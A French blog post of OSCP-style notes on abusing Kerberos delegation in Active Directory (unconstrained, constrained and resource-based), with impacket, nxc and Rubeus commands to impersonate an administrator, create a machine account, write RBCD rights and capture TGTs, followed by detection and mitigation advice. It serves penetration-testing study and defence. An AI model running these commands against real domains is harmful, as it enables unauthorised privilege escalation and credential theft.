---
lang: fr
title: "Délégation Kerberos : distinguer les trois types"
permalink: /posts/kerberos-delegation-three-types/
date: 2026-12-27 11:20:00 +0100
categories: [OSCP Notes, Active Directory]
tags: [oscp, active-directory, kerberos, delegation]
description: "Délégation non contrainte, contrainte et basée sur la ressource : où elle se règle, ce qu'il faut tenir, et pourquoi l'usurpation échoue."
---

## Quand l'utiliser

Quand vous contrôlez un compte de service ou un compte machine, ou un droit de modification sur un objet ordinateur. La délégation permet à un service d'agir au nom de ses utilisateurs : qui tient ce service peut en faire autant.

## Commandes rapides

```bash
impacket-findDelegation corp.local/user:'password' -dc-ip 10.10.10.10
```

La colonne `DelegationType` décide de la suite.

## Comment ça marche

| Type | Où elle se règle | Ce qu'il vous faut | Ce que vous obtenez |
|---|---|---|---|
| Non contrainte | sur le service | administrateur de cette machine | le TGT de tous ceux qui se connectent |
| Contrainte | sur le service, avec une liste de cibles | le mot de passe ou le hash du compte de service | n'importe quel utilisateur, sur les cibles listées |
| Basée sur la ressource (RBCD) | sur la **cible** | un droit d'écriture sur la cible, et un compte avec un SPN | n'importe quel utilisateur, sur cette cible |

Les contrôleurs de domaine apparaissent toujours en non contrainte : c'est normal, cherchez les autres.

### Contrainte

Deux étapes se cachent derrière une commande. **S4U2Self** demande un ticket vers soi-même au nom d'un utilisateur, puis **S4U2Proxy** l'échange contre un ticket vers la cible :

```bash
impacket-getST -spn cifs/srv01.corp.local -impersonate administrator corp.local/svc_web:'password' -dc-ip 10.10.10.10
export KRB5CCNAME=$(ls -t *.ccache | head -1)
impacket-smbclient -k -no-pass srv01.corp.local
```

Avec la *transition de protocole*, l'utilisateur n'a pas besoin de s'être connecté. Sans elle, le premier ticket ne peut pas être transmis et cette commande échoue : le chemin devient plus long et passe par la RBCD.

Le nom du service dans un ticket n'est pas protégé. Si la liste n'autorise que `time/srv01`, on peut réétiqueter le ticket pour un autre service **de la même machine** :

```bash
impacket-getST -spn time/srv01.corp.local -altservice cifs/srv01.corp.local -impersonate administrator corp.local/svc_web:'password' -dc-ip 10.10.10.10
```

### Basée sur la ressource

C'est le cas le plus courant, car `GenericWrite` sur un ordinateur suffit. Il faut aussi un compte avec un SPN. Par défaut, tout utilisateur peut créer dix comptes machine. Vérifiez ce quota :

```bash
nxc ldap 10.10.10.10 -u user -p 'password' -M maq
```

Créez la machine, autorisez-la sur la cible, demandez le ticket, puis nettoyez :

```bash
impacket-addcomputer -computer-name 'LAB01$' -computer-pass 'Lab-Passw0rd-2026' -dc-ip 10.10.10.10 corp.local/user:'password'
impacket-rbcd -delegate-from 'LAB01$' -delegate-to 'SRV01$' -action write -dc-ip 10.10.10.10 corp.local/user:'password'
impacket-getST -spn cifs/srv01.corp.local -impersonate administrator corp.local/'LAB01$':'Lab-Passw0rd-2026' -dc-ip 10.10.10.10
impacket-rbcd -delegate-from 'LAB01$' -delegate-to 'SRV01$' -action remove -dc-ip 10.10.10.10 corp.local/user:'password'
```

Supprimer le compte machine créé demande en général un administrateur : indiquez-le dans le rapport.

### Non contrainte

Le TGT de chaque utilisateur qui se connecte reste en mémoire. Administrateur de cette machine, attendez qu'il en arrive un, ou provoquez-le avec la coercition décrite dans [la note sur les relais](/posts/ntlm-relay-who-can-be-relayed-where/) :

```bat
Rubeus.exe monitor /interval:5 /nowrap
```

Le TGT d'un contrôleur de domaine donne des droits de réplication, donc tous les hashs du domaine.

## Erreurs fréquentes

- **Choisir un compte protégé.** Les membres de `Protected Users` et les comptes marqués « sensibles et non délégables » sont refusés. Essayez un autre administrateur.
- **Utiliser une adresse IP.** Le ticket porte un nom : utilisez exactement le même dans la commande.
- **Confondre le sens en RBCD.** `-delegate-to` est la machine où vous voulez entrer, `-delegate-from` celle que vous tenez.
- **L'horloge et les noms.** Voir [les erreurs Kerberos](/posts/kerberos-errors-and-what-they-mean/).

## Détection et atténuation

- Retirer la délégation non contrainte partout sauf sur les contrôleurs.
- Placer les comptes d'administration dans `Protected Users`, ou les marquer comme non délégables.
- Mettre `ms-DS-MachineAccountQuota` à 0, et confier la création de machines à un groupe dédié.
- Alerter sur les changements de `msDS-AllowedToActOnBehalfOfOtherIdentity` (événement 5136), sur la création de comptes machine (4741), et sur les événements 4769 dont le champ *Transited Services* est rempli.

## Références

- [Délégation Kerberos contrainte (Microsoft)](https://learn.microsoft.com/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [Wagging the Dog, Elad Shamir](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html)
- [MITRE ATT&CK T1558 : Steal or Forge Kerberos Tickets](https://attack.mitre.org/techniques/T1558/)
